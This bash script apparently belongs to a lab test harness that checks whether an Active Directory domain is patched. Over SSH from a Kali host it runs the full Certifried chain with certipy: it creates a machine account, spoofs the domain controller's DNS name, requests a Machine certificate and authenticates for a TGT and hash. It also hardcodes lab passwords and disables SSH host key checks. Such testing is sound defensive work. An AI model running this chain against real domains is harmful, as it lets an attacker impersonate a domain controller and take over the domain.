#!/usr/bin/env bash
# Item 80 follow-up: retry the patched-latest Certifried Machine certificate
# and cf$ TGT after the SMB fetch timeout in the main run.
set -uo pipefail
BR=patched-latest
. "$(dirname "$0")/lib.sh"
OUT="$BASE/evidence/02-config/2C/patched-latest"; mkdir -p "$OUT"; cd "$LAB"
guard_branch patched-latest
k() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=20 "$KALI" "export PATH=\$HOME/.local/bin:\$HOME/cep/bin:\$PATH; unset KRB5CCNAME; mkdir -p /tmp/r3/latest; cd /tmp/r3/latest; $1" 2>/dev/null; }

k "certipy account delete -u alice@lab.local -p 'P@ssw0rd-alice' -user 'CF02\$' -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-delete-old2.txt 2>&1; true"
k "timeout 150 certipy account create -u alice@lab.local -p 'P@ssw0rd-alice' -user 'CF02\$' -pass 'FakePass123!' -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-create-rerun2.txt 2>&1; echo RC=\$? >> cf-create-rerun2.txt"
k "timeout 150 certipy account update -u alice@lab.local -p 'P@ssw0rd-alice' -user 'CF02\$' -dns dc01.lab.local -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-update-rerun2.txt 2>&1; echo RC=\$? >> cf-update-rerun2.txt"
for i in 1 2 3 4 5; do
    k "rm -f cf.pfx; timeout 200 certipy req -u 'CF02\$' -p 'FakePass123!' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template Machine -out cf > cf-req-rerun2.txt 2>&1; echo RC=\$? >> cf-req-rerun2.txt"
    if k "grep -q 'Successfully requested certificate' cf-req-rerun2.txt" >/dev/null 2>&1; then log "req OK attempt $i"; break; fi
    log "req attempt $i failed, retry"; sleep 60
done
k "rm -f cf.ccache; KRB5CCNAME=/tmp/r3/latest/cf.ccache timeout 150 certipy auth -pfx cf.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-auth-rerun2.txt 2>&1; echo RC=\$? >> cf-auth-rerun2.txt"
k "timeout 120 certipy account delete -u alice@lab.local -p 'P@ssw0rd-alice' -user 'CF02\$' -dc-ip 10.0.0.10 -ns 10.0.0.10 > cf-delete-rerun2.txt 2>&1; echo RC=\$? >> cf-delete-rerun2.txt"
for f in cf-create-rerun2 cf-update-rerun2 cf-req-rerun2 cf-auth-rerun2 cf-delete-rerun2; do
    SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null kali@10.0.1.154 "cat /tmp/r3/latest/$f.txt" 2>/dev/null > "$OUT/$f.txt"
done
{
  echo "item80 Certifried machine cert retry, $(date '+%d/%m/%Y %H:%M:%S')"
  for f in cf-create-rerun2 cf-update-rerun2 cf-req-rerun2 cf-auth-rerun2; do echo "[$f]"; grep -aE 'Successfully|Request ID|0000200B|CONSTRAINT|Got TGT|Got hash|error|Error|RC=' "$OUT/$f.txt" 2>/dev/null | head -6; done
} > "$OUT/rerun-summary2.txt"
cat "$OUT/rerun-summary2.txt"
echo "RESULT: ITEM80B_DONE"
